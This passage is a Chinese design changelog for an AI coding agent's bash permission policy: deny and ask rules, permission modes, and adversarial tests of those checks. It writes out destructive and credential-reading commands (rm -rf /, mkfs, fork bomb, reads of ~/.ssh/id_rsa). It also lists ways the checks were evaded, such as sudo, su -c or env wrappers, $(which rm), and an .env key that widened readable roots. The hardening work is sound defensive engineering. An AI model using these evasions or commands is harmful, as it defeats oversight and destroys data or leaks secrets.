   分隔（`-S '…'`）、簇内（`-iS`）、长选项（`--split-string=`）与尾部 argv 追加（`env -S rm -rf /`）。

**随本批一并修正的两处判定面（自审补）**：
- **命令替换里的 ask 也生效**（`policy.ts` 的 `匹配规则段`）：子段此前「只许命中 deny」，而 `rm -r` 是新增的 ask
  ⇒ `echo $(rm -r /)` 会被静默放行。现在 deny/ask 都看进去，**allow 仍不许借道**（不放宽权限）。
- **multi-call 展开改变只读档自动放行面**（如实记）：`busybox ls`/`busybox cat f` 在 read-only 档由 ask 变 allow——
  剥到 applet 后它就是 `ls`/`cat`，与 `env ls` 的既有口径一致；`busybox rm -f f` 仍是 ask（applet 有副作用）。
- **转义后的非元字符不再算「动态词」**（如实记）：`cat a\ b` 在 read-only 档由 ask 变 allow（解转义后
  token 是 `a b`，本来就不是动态词；元字符转义如 `cat \*` 仍是动态）。这是「分词更准」的连带变化，
  不是放宽门禁——只读白名单程序的只读调用多了一条免问。

**边界（如实记，真边界仍是 OS 沙箱）**：
- **程序路径不归一**：`./rm`、`<cwd>/rm` 仍不命中 `{program:'rm'}`（`/bin/rm` 之所以被拒是**逃逸门**，
  不是规则命中）。按 basename 归一会误伤仓库里同名的本地脚本，本批不做；要做得先定「哪些 basename 可归一」。
- **解释器选项表只覆盖已知取值项**：bash `-o/-O/--rcfile/--init-file`、zsh `--emulate`、shell 短选项的
  附着/分隔两种取值写法均已覆盖；但 cmd 的 `/c"…"` 附着写法、fish 的 `-Cfoo`/`--init-command=…` 附着写法、
  PowerShell 参数**前缀缩写**（`-comm`）与 GNU 长选项唯一前缀缩写（`rm --rec --fo`；本机 BSD rm 不支持、
  **未核实**）仍可能看不见内层。本批**不引入**「未知选项 fail-closed」的新判定面（那要新增段字段 + ask 路径）。
- **multi-call 剥壳占包装链层数**：`env command busybox rm -rf` 仍落在「包装链深度上限 2」的既有残余内。
- **两套分词器仍是两套实现**（#73 建议的「合并成一个」没做）：双引号/续行/ANSI-C 语义已对齐，
  但**空引号 token** 与「遇元字符即拒分词」是 `tokenizeCommand` 的既有契约差异（如实保留）。
- `${…}` / heredoc / 函数体等既有残余不变（见 `policy-history.md` 的 S-04 边界节）。
- `rm -r` 改成 ask 是**产品取舍**（issue #49 的判据）：递归删除常见但不可恢复；只有递归没有强制时交人看一眼，
  而不是像 `rm -rf` 那样硬拒。

**测试**：`bash-escape.test.ts`（分词转义语义：引号/续行/ANSI-C 的字母与数值转义/`$"`）、`bash-rules.test.ts`
（参数集合矩阵、`--` 边界、双引号反斜杠、差分不变式（含续行/ANSI-C/`$"` 样本、`ok:true` 硬断言）与空 token
契约差异）、`bash-command-scan.test.ts`（multi-call / 簇 / 带值选项 / 附着取值 / zsh `--emulate` / PowerShell 编码 /
env `-S` 全写法 / ANSI-C 引用 / 命令替换 ask / `--` 边界 / 只读档 multi-call 行为 + policy 层「同一语义必须同判」
矩阵）、`policy.test.ts`（默认规则的既有正反例不变）。

**自审（两轮，独立 subagent）**：
- 第一轮抓出并已修 5 项（续行只丢反斜杠的 bug、zsh `--emulate`、`参数集合` 越过 `--`、命令替换 ask 被忽略、
  multi-call 自动放行面变化未写明）+ 同族两个内层洞（env `-S`、`$'…'`）。
- 第二轮复核又抓出 4 项并已修：①第一版把 `zsh -opipefail` 的附着值当成「吃下一个 token」，把 `-c` 吞掉——
  **是本批引入的 deny 回退**（旧实现对它是 deny），现按「簇中字母后的剩余字符=附着值」区分；②env `-S` 只覆盖了
  「整串在引号值里」一种写法，值附着/尾部 argv 追加/簇内 `S` 仍 allow，现按 env 真实语义拆；③`$'…'` 只解单字母
  转义，`\xHH`/八进制仍 allow，现补数值转义；④差分测试的 `if (!旧.ok) return` 是空断言、且样本没覆盖续行/ANSI-C，
  现改成 `expect(旧.ok).toBe(true)` 并补样本（`tokenizeCommand` 同步补续行/ANSI-C/`$"` 语义）。

## 演进：bash 凭据门补变量展开（issue #50，2026-11-19）

**问题（实测）**：`cat ~/.ssh/id_rsa` 是 deny，但 `cat $HOME/.ssh/id_rsa` / `${HOME}` / `"$HOME/..."` 在
workspace 档**放行**。根因：凭据判定按分词后的**字面文本**比较，`~` 会展开、`$HOME` 不会 ⇒ 被当成
cwd 内的相对路径；而 `read` 早已按绝对路径拒同一文件——同一份策略、两条路两种结论（与 issue #30
同源的另一种写法）。

**做法**（`agent/credential-paths.ts`，从 `policy.ts` 拆出，顺带让 policy 回到 800 红线内）：
- **单一短名单**：`凭据类路径` 由 bash 凭据门与路径工具门共用（原先散在 policy 里，拆模块后仍是同一份）。
- **只展开已知变量**：`展开已知变量` 只认 `HOME` / `PWD`（`$HOME` / `${HOME}` / `$PWD` / `${PWD}`），
  展开后再走既有口径「命中短名单 **且** 跨出可及根 ⇒ deny」；`~` 照旧展开。
- **静态判不了就 fail-closed**：仍含其它变量/命令替换时，**形状像凭据**才 `ask`（`$SECRET_DIR/.ssh/id_rsa`），
  形状不像（`$SOME_DIR/notes.txt`）与改动前一致地不看。
- **界内不拦不变**：`$PWD/.env` 仍在可及根内 ⇒ 不 deny（项目自己的 `.env` 是正常开发对象）。

**边界（如实记）**：命令段不带「引号种类」信息，所以 `cat '$HOME/.ssh/id_rsa'`（单引号里**不展开**、
实际是 cwd 里的字面文件名）会被当成变量而 deny/ask——方向是 fail-closed，不是放宽；要精确得让
`命令段` 保留引号信息，本批不做。变量展开只对**路径形状**生效，不试图还原 shell 的完整变量语义。

**测试**：`policy.test.ts`（`$HOME`/`${HOME}`/引号写法 deny、`$PWD` 界内不拦、未知变量+凭据形状 ask、
普通文件与无变量对照）。

## 演进：`acceptEdits` 只影响**文件写**（2026-11-25）

`--permission-mode acceptEdits`（`spec/b1-cli.md`）落成 `PolicyConfig.autoApproveEdits`，**只**改
`pathToolAutoApprove` 的一处判定：`workspace` 档下工作区内的 `write` / `edit` / `multiedit` 不再逐次确认；
bash（无沙箱时）、external 工具、跨根读一律照旧问。

为什么不是新增第四档 profile：加档会让「policy / 交互式 shell / plan 模式」的三向对账多一维（那条对账
是 `spec/policy.md` 里钉死过的），而这个语义恰好是「workspace + 文件写自动」一个组合。
判据：`packages/core/test/agent/policy.test.ts` 的正负对照（开 ⇒ allow / 没开 ⇒ ask / `touch a.txt` 不受影响）。

## 演进：`bypassPermissions` 真的**不再问**（2026-11-25，第二半）

第一半（同日）只把 `bypassPermissions` 映射成「危险模式」，但 policy 的 `问()` 仍会拦下三类：
跨根读、低档副作用命令、危险模式表的 `ask` 档。用户现场「我还要全部放开的那种」⇒ 补
`PolicyConfig.autoApproveAsks`：`问()` 一进来就按「用户点了允许」放行（用的 `askInput`，与真批一次
逐字等价，沙箱/cwd 都在里面）。

**边界（刻意保留）**：`问()` **之前**的硬墙一个不少——禁命令、逃逸门、跨根写 `deny`、凭据短名单 `deny`、
plan 只读的拒。装配层同时**不挂**重复调用确认（`doomLoopConfirm`），否则「又在原地打转」的那一下仍会弹。
理由：用户要的是「别打断我」，不是「把删家目录/读 ssh 私钥也交出去」；真要连这些也放开，
那是另一个显式开关（未做，且建议不做）。

判据：`core/test/agent/policy.test.ts`——同一条跨根读在普通档是 `ask`、在 `autoApproveAsks` 下是 `allow`；
凭据文件 / 跨根写 / `rm -rf /` 仍是 `deny`。

## 演进：`dontAsk` —— **只拒不问**（2026-11-25，补齐五档的第二半）

`--permission-mode dontAsk`（`spec/b1-cli.md`）落成 `PolicyConfig.autoDenyAsks`：所有走到 `问()` 的确认
**直接拒**，理由里点名 `dontAsk` 并给出**真能生效**的出口（换一个不需要确认的做法 / 换掉这一档去有人的入口 / 把这条 ask 写进
`permission.rules` 预批——最后这条只在 ask 可被规则预批时给，见口径 1）。

**为什么需要它单独一个字段**（而不是「没有确认通道就够」）：无通道时行为**碰巧**一样（fail-safe 拒），
但那是**推断出来的**；`dontAsk` 是**显式声明**——CI 里配只读工具跑审查时，模型应当立刻知道「这里不会有
人批」，而不是先撞一次超时。wave 的可复用审查 workflow 正是 `permission-mode: dontAsk` +
`tools: Read,Glob,Grep,Bash` 这一组合。

**五条口径**：

1. **预批 allow 规则不被它拦**：`permission.rules` 里用户**事先给过**的授权不是「问」，所以判定顺序是
   `autoApproveAsks` 守卫 → 用户 allow 规则命中即放行 → 才到 `autoDenyAsks`。这条是 `dontAsk` 的**主要用法**
   （CI 里 `dontAsk` + 预批只读工具，与 wave 的可复用审查 workflow 同构）；反过来把它挪到 allow 之前，
   会让预批全部失效、这一档只能靠 `danger-full` 才跑得动，与用途相反。
2. **两个开关同给取保守**：`autoDenyAsks` 与 `autoApproveAsks` 同时出现说明有人配错了，此时**停**比**跑**安全
   （`autoApproveAsks` 的放行在 `autoDenyAsks` 为真时不生效）。
3. **侧路一律不挂**（三条 + 一条）：Guardian 的确认通道（`review` ⇒ error 即拒）、「又在原地打转」的确认条、
   `escalate` 升级工具（它内部调 `askUser`，不经 policy）、以及 CUA 的首次同意通道——否则「不弹」会在这些
   不经过 `问()` 的路上漏。判定收在 `confirmChannelsOf`（`cli/src/permission-mode.ts`）的四个字段里
   （`doomLoop` / `guardian` / `escalate` / `cua`），装配层只消费它，不再各自三元。
4. **`dontAsk` 不改档位，只改「问」的行为**（2026-11-25 定案，两轮独立审查各批了半个方向，这里记全）：
   - 第一版保留 env 档 ⇒ 被批「env 缺省是 `danger-full`，那一档几乎不产生 ask ⇒ 这一档形同虚设」；
   - 第二版缺省改 `workspace` ⇒ 被批「`workspace` + OS 沙箱可用时 bash 自动放行并可写工作区 ⇒ 与『直接拒』相反，
     等于**静默放宽**」。
   两条批评指向同一件事：**这一档不该同时承担「改档」的职责**。它只承诺「不弹」——本来要问的直接拒，
   本来不问（按档放行）的照常放行。CI 里的正确用法是**组合**：`DALUO_PROFILE=read-only --permission-mode dontAsk`
   （只读 + 不弹，正是 wave 可复用审查 workflow 的形状）。
5. **入口不递确认通道**：`setupSession` 在 `dontAsk` 下把 `confirm` 从返回值里摘掉（`permissionModeAutoDeny`），
   于是三个入口的 `...(s.confirm ? { askUser } : {})` 天然不递——这是「不会弹」的**结构保证**：
   用户插件在 `tools/pre-execute` 直接返回 ask 也不经 policy，光改 policy 只是「主路径不弹」。

**判据**：`core/test/agent/policy.test.ts` —— 同一档同一动作（跨根读）：无开关是 `ask`、开了是 `deny` 且
理由含 `dontAsk` 与出口；两开关同给时**未预批**的拒、**预批过的仍放行**（两条是同一件事的两面）。
`cli/test/permission-mode.test.ts` —— 五值全收 + **真装配行为**（真 `setupSession` + `dispatchPreExecute`：
`dontAsk` 下跨根读是 `deny` 且确认通道一次没被调；阴性对照在 `default` 档是 `ask`）；
`policyKnobsOf` 的六档语义（**`dontAsk` 不改 env 档、不拆危险模式**；`default` 完全按 env）；
`confirmChannelsOf` 的四个字段（三条侧路 + CUA）；CUA 按档位接（开着 CUA 时才有 `cuaConsent` 可观察）；
「原地打转」用**真 `AgentRunner`** 跑 5 次同一调用判它一次都没弹（且第 3 次起 fail-closed、理由说「世界没有变」）。
`cli/test/exit-code-e2e.test.ts` —— **五档**真子进程都不落用法错 42。
`core/test/agent/policy-facts.test.ts` —— `[context:policy]` 在 `dontAsk` 下说「不会弹、直接拒 / 不会有人来批」
（不许落进 workspace 那句「会问你」），确认通道写「不适用」；阴性对照仍在。

**不覆盖的边界（如实记）**：① 用户插件在 `tools/pre-execute` 返回 `ask` —— **已收口**（见口径 5：不递通道 ⇒ fail-closed）；
② `ask_user_question`（模型主动提问）不受影响——「不弹」只指**权限确认**；
③ trust 门（目录信任）不受权限档影响；④ workspace 档对**无 shell/external/pathScoped 元数据**的工具是
直接放行（`policy.ts` 的兜底 allow）⇒ `dontAsk` + 默认工具面 ≠ 只读，CI 里还要把工具面收窄到只读那几个。


## 演进：链式命令**按段授权**（`P-02`，2026-11-26）

**动机有两半，安全那一半更重要**：

1. **`deny` 曾被复合命令绕过**：`shell前缀命中` 依赖 `tokenizeCommand`，而它对含 `&&` / `||` / `;` / `|` 的命令
   一律回 `ok:false` ⇒ 前缀匹配不命中。于是 `echo x && git push` 里的 `git push` **匹配不到**
   「禁 git push」那条规则。这是**安全缺口**，不是体验问题。
2. `allow` 同理：「每段都在白名单里」的 `cd sub && ls` 也永远要问。

**落法**（`bash-chain.ts` 的 `切链式段` + `permission-rules.ts` 的 `段授权链式`）：

- 在**顶层**控制符（`&&` / `||` / `;` / `|`）处切段；引号内的控制符**不切**。
- **两遍走，顺序要紧**：先对所有段判 `deny`（任一段命中 ⇒ 整条 deny，并点名是哪一段），
  再判 coverage（**每**段都被某条 allow 覆盖 ⇒ 整条放行，规则可以各不相同）。
  一遍走会在第一段未覆盖时提前返回，后面那段的 deny 永远判不到——**那正是本刀要堵的漏洞**。
- **任一段都没有覆盖 ⇒ 不自动放行**（回落档位判定/ask，与改动前同义）。
- **判不准就不判**：未闭合引号、反斜杠续行、重定向（`<` `>`）、命令替换（`$(` / `` ` ``）、子 shell（`(` `)`）、
  变量（`$`）、通配（`*` `?`）、花括号展开（`{` `}`）、单用 `&`（后台）、空段 ⇒ `not-applicable`，
  整条交回旧路径。**宁可多问，不可错放。**
- **`#` 一律判不准**（第三轮审查 P0）：bash 里词首 `#` 开始注释、注释内**不执行**；切段器不建模注释，
  注释里的撇号会被当成开引号 ⇒「切出来的段」与「bash 实际执行的命令」**错位**（方向不确定）。
  错位两个方向都可能错 ⇒ 不在这里判；`deny` 仍由 `粗扫deny` 兜底。
- **引号内的命令替换也判不准**（第二轮审查 P1-1）：双引号里的 `$(...)` / 反引号**照样会执行**，
  而引号内的控制符不该切段 ⇒ 双引号里出现 `$` / 反引号即整条 `not-applicable`。
  **单引号例外**（那里是字面量，bash 不展开）——判不准会把 `echo '$(id)' && ls` 这种正常命令也挡掉。
- **换行 / CRLF 是分隔符**（第一轮审查 P0-1）：bash 把 `\n` 当 `;` 用，而分词器此前不认它 ⇒
  `ls && echo hi\ngit push` 会被当成「第二段含换行」，deny 失效且可能被 allow 放行（**本刀新引入的越权路径**）。
  现在 `\n` / `\r`（`\r\n` 当一个）在切段时按分隔符处理，**同时**把 `\n`/`\r` 加进 `bash-rules.ts` 的
  `META`（单段带换行 ⇒ 判不准 ⇒ 不命中前缀规则）。
- **deny 有粗扫兜底**（P0-2）：判不准时 `段授权链式` 整条 `not-applicable`，若 deny 也跟着失效，那在
  `bypassPermissions` 下就是**直接执行**。所以 deny 走三条路，从严到粗：① 整条前缀命中；② 按段；③
  **`粗扫deny`**——用 `splitSegments`（换行/控制符都切）切出的每段再判，段分不出词时退化成**子串**判。
  只用于 deny（多判几条只会更严）；**放行侧仍然要严格**。
- **两遍走有判据钉住**（第二轮审查 P1-2）：能区分单遍的样本是「**首段未被 allow 覆盖、后段命中 deny**」——
  单遍走会在首段提前返回 `uncovered`，`deny` 永远判不到。第一版的用例首段都被 allow 覆盖，所以单遍也绿
  （那段注释等于一段无护栏的承诺）。
- **过宽规则照旧拦**：链式里任一条覆盖段的 allow 若被 `过宽放行原因` 判为过宽（`npm` / `bash` / `python` …），
  整条**不自动放行**（与单段同一判据）。第一版只看第一段，于是 `ls && npm run evil` 会被放行——判据钉住了。

**判据**（`core/test/agent/bash-chain.test.ts` **26 条**）：切段（四种控制符 / 引号内不切 / 九类判不准）·
段授权（每段覆盖 ⇒ allow / 未覆盖点名 / **任一段 deny ⇒ 整条 deny** / 判不准 not-applicable）·
真 policy 五条（**deny 不再被绕过** / 每段 allow ⇒ 不问 / 未覆盖仍问 / 带重定向仍问 / **过宽在第二段也拦**）。

**变异验证 11 处**：deny 不看按段 / allow 不看按段 / 过宽不查链式 / 只走一遍 / 切段放过重定向 /
换行不切段 / 分词器不认换行 / deny 不做粗扫兜底 / 链式放行不带 `askInput` / `#` 当作普通字符 /
双引号内替换不判不准 / 单引号内也判不准（误伤）/ 又变成单遍走 —— 逐个变红。
**一处如实记**：policy 层「按段 deny」那条接线删掉**不会红**（被 `粗扫deny` 完全覆盖）——两者是纵深防御，
不是「各拦一半」；声明按实际写，不夸成两处都必要。

**边界（如实记）**：只支持**顶层**控制符；子 shell / 通配 / 变量 / 重定向那类复合写法仍走旧路径（该问还是问）。
与 `bash-command-scan.ts` 的分工：那个判**只读安全语义**（每段 argv），本刀判**用户预批覆盖**（每段是否被规则放行）——
两者都要求「每段都成立」，但判据不同，不合并成一份（合并会让一处放宽两处松）。

## 演进（2026-12-04）：对表 DSH 删掉内置硬墙；内置那条 ask 也跟档位

**用户两问两答**（当天定稿，不引申）：① 硬墙 → **删掉内置硬墙，严格对齐 DSH 的权限模型**；
② 「完全放开档还弹内置规则的确认」→ **修：内置规则的 ask 也降级**（用户自己写进配置的 ask 规则**照问**，
不被吞掉）。

**为什么是删，而不是把墙做准**：2026-11-19 那批墙是**形态式**的——`rm` 规则只看「递归 ∧ 强制」这一形态、
不看目标（`rm -rf node_modules` 与 `rm -rf /` 同判），`chmod -R` 不看位值，`chown -R` 不看属主。
做准需要「目标解析」这一层判定面（`claude-code` 走的是目标黑名单），本仓没有也不打算有。
于是只剩两个诚实选项：留形态式的墙（真实工作被误拒，用户已多次踩到），或按用户要求删掉，
把边界交给 OS 沙箱 + 凭据短名单 / 逃逸门这两道**与命令形态无关**的 deny。

**对表的是「可见行为」，不是实现**（`spec/comparison-protocol.md` 的口径）：参考 DSH 的模型——权限是一对
`(沙箱档, 审批策略)`，`danger-full-access + never` 的可见结果是「不弹、不拦命令内容、只受沙箱边界约束」。
DSH 侧证据（2026-12-04 直读源码）：`packages/interaction/permission-presets/src/index.ts:186-194`（完全放开档 =
沙箱 `danger-full-access` + 审批 `never`）、`packages/interaction/user-approval/src/index.ts:58-75` 与 `:296-301`
（`never` 下 fail-closed：直接判 `rejected`，不弹窗）、`packages/shell/tool-bash/src/index.ts:505-511`
（bash 唯一会 ask 的情形是**显式** `sandbox_permissions` 升级请求，不是命令内容）、
`grep -rn 'denyCommand|blockedCommand|commandDeny|forbiddenCommand' packages/sandbox packages/shell` ⇒ 0 命中
（DSH 内核没有命令内容层策略）。
**不是「我们跟 dsh 一致」**：本仓完全放开档是 fail-**open**（放行），DSH 的 `never` 是 fail-**closed**（默认拒）；
两者只在「这条命令不产生确认弹窗」这一点上同款。这点必须写清，否则下一个人会把行为读成全等。

**改了什么（同 commit）**：
- `agent/danger-patterns.ts`：删 `处置: 'ask' | 'deny'` 字段与 `危险处置` 类型，全表只产生 `ask`；
  原 `deny` 项（`system-power`：`poweroff`/`halt`/`shutdown`）变 ask。表仍是「理由可读 + 结构判定」的一层，
  只是不再宣称自己是硬墙。
- `agent/policy.ts`：`DEFAULT_FORBIDDEN_RULES` → `DEFAULT_BASH_ASK_RULES`，只剩一条 `rm -r`（递归删除 ⇒ ask）；
  `DEFAULT_FORBIDDEN` 子串表**删除**，`forbiddenCommands` 缺省 `[]`（用户要墙就自己配，语义不变）。
- 规则装配顺序改为**用户规则在前、内置 ask 在后**（DSL 先命中先处置）：内置 ask 排前面会遮住用户的
  `{program:'rm', action:'deny'}`——`policy.test.ts` 当场抓到（期望 deny 实得 allow）。用户的规则是他的决定，
  优先级必须高于产品自带默认。
- 内置那条 ask 在 `danger-full` 档**降级为不问**（落回正常处置，不直接 allow，理由同本文件 2026-12-04 上一节）；
  识别方式 = **对象同一性**（`DEFAULT_BASH_ASK_RULES.includes(命中.rule)`），不给 `BashRule` 加字段、不靠字符串比对。
- 确认条文案带上规则 `reason`（以前 `reason` 只出现在 deny 文案里）。

**后果（如实记）**：完全放开档下 `rm -rf /`、fork 炸弹、`mkfs.ext4 /dev/sda`、`shutdown`/`poweroff`
**真的会执行**——没有确认，也没有内置 deny。仍会拒的只有：越界写、凭据短名单、逃逸门、plan 只读约束、
用户自配的 `forbiddenCommands` 与 `{action:'deny'}` 规则。低档（`workspace` / `read-only`）里 `rm -r`
仍是「只给一次性确认」的 ask（内置唯一一条 ask）。

**判据**（`packages/core/test/agent/policy.test.ts` 的「内置确认规则」一组 + `danger-patterns.test.ts`）：
完全放开档 `rm -rf /` / `rm -fr /` / `chmod -R` / `chown -R` / `mkfs` / fork 炸弹 ⇒ allow；
`workspace` 档 `rm -r dir` ⇒ ask 且问句含「递归删除」、完全放开档同一条 ⇒ allow；
用户 `bashRules` 的 ask / deny 在完全放开档照旧生效；用户 `forbiddenCommands` 在完全放开档照拒。

**判据的第二波**（第一次只跑定向套件，全量 `npm run check` 暴露 7 文件 58 条红，全部是「拿 `rm -rf /` 当便宜拒样本」）：
`bash-command-scan.test.ts` 的 52 条「同语义同判」把墙挪进文件（`样本墙` = 与旧内置默认逐条等价的 `bashRules` +
子串表，`判()` 里用户规则在前），扫描器判错照样红、产品缺省值不再被钉成墙；`permission-modify.test.ts` 那条
「改写后的输入必须重过 policy」用 `rm -rf /` 当样本，硬墙删除后**真执行了**（`rm: "/" may not be removed`——
靠 macOS 自己拒删根目录才没出事），改成凭据样本；`policy-persist-rule.test.ts` 同类替换；
`eval/suites/core/03-boundary-deny.json` 会**真跑会话**且内含一步 `rm -rf /`，改样本时先试过「越界写」
（`echo x > {{界外}}/…`）——实测逃逸门只管 `cd`、不拒重定向，拿不到 `policy-denied`，最终用 `cd {{界外}} && ls`；
`postmortem/0018` 两个可机验指针随删代码漂位（`danger-patterns.ts:236→:219`、`policy.ts:713→:704`）已重指；
`packages/core/api-surface.json` 重生成。全量终局 831 文件 / 9345 条绿。

**历史文件不追认**：`policy-history.md` / `permission-response-history.md` 里以 `rm -rf /` 为 deny 样本的旧口径
（如 `G6-32` 的「批过 bash，`rm -rf /` 照样拒」）是**当时的**事实，不再成立但**不改写**；对应判据已迁到凭据样本
（`permission-session-grant.test.ts`、`skill-allowed-tools.test.ts` 的 `[AC-4]`、`plugin/composition.test.ts`、
`cli/test/policy-check.test.ts`、`cli/test/policy-default.test.ts`）。

## 演进（2026-12-04）：对抗测试打出两个洞 —— `.env` 能拆读侧边界、deny 被包装绕过

`U-37` 删掉内置硬墙之后，权限模型只剩三样：**用户自己配的规则**、**凭据短名单**、**逃逸门**。
针对这三样各打一轮对抗测试（纯 `createPolicy` 判定探针，不执行命令），两条塌了，一并修掉（`U-38`）。

**P0：仓库自带的 `.env` 能改可及范围**。`项目ENV禁设`（issue #54）原先把键分两类排除——「提权开关」
与「网络暴露/凭据」；缺了第三类「**能力面**」。实测链：`.env` 写 `DALUO_SKILL_ROOTS=/`
⇒ `skillRootsFromEnv` 给出 `{dir:'/'}` ⇒ `readOnlyRoots` 变成 `['/']` ⇒ 凭据短名单在
「路径在可及根内 ⇒ 继续」那一支对**所有**路径跳过 ⇒ `read ~/.ssh/id_rsa` 不拒不问。
同一类风险键一并排除：`DALUO_PLUGINS` / `DALUO_PLUGINS_FILE`（宿主进程装代码）、
`DALUO_MCP_SERVERS` / `DALUO_LSP_SERVERS`（起任意进程）、`DALUO_COMPUTER_USE`（控桌面）、
`DALUO_SANDBOX_NETWORK`（改沙箱出网）。

**第二道（不依赖名单完整）**：`skillRootsFromEnv` 拒掉「宽到罩住整个家目录」的根 —— `/`、家目录本身、
家目录的祖先（`/Users`、`/home`）。判据是「家目录是否落在它里面」，所以 `~/my-skills` 照收。
被丢时在 stderr 出声（静默丢弃会让用户以为自己配了）。

**为什么不把 `/` 当成用户的自由**：「可及根」被凭据判定当成 1 bit 用（界内即用户自负），
`/` 与 `~/skills` 不是口味差别而是量级差别——根一旦罩住家目录，凭据短名单与跨根读门**同时**失效。
`permission.readRoots`（用户设置文件）不受这条限制：那是用户显式写的，不是仓库/环境变量给的。

**P1：用户 deny 规则要穿透包装**。实测 `{action:'deny', prefix:'rm'}` 对 `sudo rm x`、`env A=1 rm x`、
`xargs rm x`、`bash -c "rm x"` **全部 allow**——旧实现只拿 `tokens[0]` 比前缀。修法：deny 侧复用分词结果
剥掉包装层（`sudo`/`doas`/`env`/`nice`/`nohup`/`time`/`command`/`exec`/`builtin`/`xargs`，带值选项连着值一起丢）
并对 `bash/sh/zsh -c` 的内层命令递归判一次（深度 ≤ 2）。

**只对 deny**：allow 侧仍走严格前缀——剥包装去放行等于放宽权限（`{prefix:'npm'}` 不该因为
`sudo npm test` 而命中）。判不准时（分词失败）deny 退化成子串，allow 维持不命中。

**来源**：与 `bashRules` 那条路（`匹配规则段` 走 `命令段.层`）对齐强度——**同一个语义不该两份实现、
且不该弱的那份在真管事的路上**。这次把穿透接在 `单条命中` 里，`命中权限规则` / `段授权链式` / `粗扫deny`
三条调用路径一次覆盖。

**判据**：`permission-rules.test.ts` 的「deny 必须穿透包装」一组（9 条正例 + 4 条反例）、
`skill-roots-env.test.ts`（3 条宽根 + 1 条正常根）、`cli/test/project-env.test.ts` 的能力面键一组；
探针复跑：B 五条 deny、env 链 `env={}` / `roots=[]`。

**已知未修（如实记，范围外）**：凭据墙仍是**字符串启发式**——`dd if=$HOME/.ssh/id_rsa`、
`tar -C ~ -cf - .ssh`、`node -e 'readFileSync(...)'` 仍 allow；`~/.git-credentials` 不在名单；
`$(which rm) -rf dir` 绕过 `rm -r` 的 ask；逃逸门看不见 `bash -c "cd /tmp && ls"` 的内层。
这几条要么需要 OS 层 read-deny（会改变「沙箱只管写」的现有语义），要么需要改判定形态，留待单独决策。

**顺带反驳一条静态假设**：`cat ~/.??h/id_rsa` / `cat ~/.ss?/id_rsa` **不**绕过凭据正则（拒）——
`id_rsa` 这个**文件名**本身在名单里，通配只影响目录段。这条记在这里是为了防止后人按错误的静态结论去"修"。

### 第二轮：修完再打一遍，补丁自己又被绕开两处（同日）

「修好了」不是证据，**拿新探针再打一遍修出来的墙**才是。第二轮专打补丁本身（`.scratch/adv/probe-adv2.ts`），
又打穿两处：

**① 宽根上限挡不住路径变形与软链**。第一版判据是纯字符串比较（「家目录是否以它开头」），于是
`//`、`/.`、`/Users/..`、`/Users/<user>/`、`ln -s / /tmp/x` 逐个穿过——它们字符串上都不「像 `/`」，
`resolve` 之后全是 `/`，软链连 resolve 都看不出来。修法：`规范根` = **先 realpath（软链），失败再 resolve**
（`//` / `/.` / `..` / 尾斜杠），技能根只在启动时解析一次，允许这一次 IO。`createPolicy` 装配时也把
`readOnlyRoots` 各 `resolve` 一次——只防「写法与实际宽度不一致」的手滑，**不做宽度限制**：
`permission.readRoots` 是用户自写设置，宽度由他定（闸在「环境变量/仓库 `.env` 替用户决定」那条路上）。

**② 间接执行器只列了一族**。第一轮的表是 `sudo`/`env`/`xargs`/`nohup`/`time`…，第二轮实测
`su -c "rm x"`、`su root -c "rm x"`、`chroot / rm x`、`script -qc "rm x" /dev/null`、`timeout 5 rm x`、
`setsid rm x`、`busybox rm x`、`stdbuf -o0 rm x`、`strace -o /dev/null rm x` **全部 allow**。
补名字治不了这个，得把「内层程序在哪」显式化：`包装程序` 从 `名字 → 带值选项[]` 改成
**形态表** `{ 带值?, 跳位置?, 命令串选项? }`——`timeout 5 rm` 是「抢一个位置参数」，
`chroot / rm` 同理，`su -c "…"` / `script -c "…"` 是「选项里是一整条命令串」（要递归分词），
剩下的是「原样接着传」。新增一个包装程序只要声明它属于哪种形态。
`su root`（无 `-c`）不再被剥出一个不存在的内层程序——不能为了多拦而把用户名当命令。

**③ 前置赋值不是程序名**（同日补，来源是外部审计 `agent-dispatch.md` 第 2 条的后半句）：
`GIT_TERMINAL_PROMPT=0 git push` 这类「挂个环境变量免得交互」的常见写法，第一/二轮都漏了——
剥包装只看 `剩[0]`，赋值被当成程序名，于是 deny 整条失明。修法：剥之前先跳过行首的
`KEY=VALUE`（`env` 的分支本来就有这一步，被提到最前面）。`A=1` 这种纯赋值不跑命令，不命中。

**④ 扫描器的剥壳层数是固定 2，与 permission-rules 那套不共享**（同日，来源 `agent-dispatch.md` 第 1 条）：
两套实现各有一份「剥包装」，`permission-rules` 的第二轮改成形态表后**无层数限制**，而
`bash-command-scan`（走 `DEFAULT_FORBIDDEN_RULES` 与危险模式表的正是它）仍写着 `包装最大层数 = 2`
⇒ `env env env rm -r x` 解出的 `program` 是 `env`，「递归删除每次确认」与「提权执行 `sudo` 每次确认」
双双失明。修法：**剥到剥不动为止**（上限抬到 16 只为防病态输入），真到上限还没剥完就把这段标成
`动态`（不可自动放行）——解析不完的命令不能当它是安全的。`内层最大深度` 2→6、子 shell 2→4 同理
（三层 `bash -c` 嵌套此前从第 3 层起就看不见）。

**⑤ 危险模式表的两处单一判据**（同日，来源 `agent-dispatch.md` 第 3、5 条）：
`git push -uf` 不命中「强制推送」——它只比精确 token `-f`/`--force`，而同文件的 `git clean` 用的是
`短选项含`（同一张表两把尺子）；改成短选项簇 + `--force[-with-lease]`。
`remote-pipe-shell` 只在**顶层且多段**时判，于是 `bash -c "curl … | sh"` 内层那条完全不判——
而限流/注入下这是最自然的一条写法；改成**每层列表都判**（仍保留多段前提，`echo "curl x | sh"` 不误伤）。

**仍然是尽力而为**：这层剥得掉已知形态，剥不掉 `$(which rm)`、变量拼接、here-doc。
deny 穿透的目标是「用户写的规则别被一层最普通的包装当摆设」，不是不可绕——`danger-full` 下本来就能真跑。

**第二轮判据**：`permission-rules.test.ts` 的「间接执行器」一组（10 正 + 2 反）、
`skill-roots-env.test.ts` 的「变形写法」「软链」两条。**先红**：修前 3 条（`//`、软链、`su -c`），修后 44 条全绿。
**探针复跑 0 红**，并留两条说明项（不是缺陷）：`readOnlyRoots` 直接给宽根仍放行（用户自写设置）；
`workspace` 档 + 有 OS 沙箱时 bash 整体放行（`policy.ts` 既有语义）——所以「allow 侧没被带松」
只能在**规则层**验（`命中权限规则` 对 `sudo npm test` / `env A=1 npm test` / `bash -c "npm test"` 全 miss）。

## 演进：强推与「管道给 shell」的等价写法（2026-12-04 第三轮对抗）

两处都是**单一判据**的老毛病（`U-38` 第四轮同族），第三轮对抗又打出各三种等价写法：

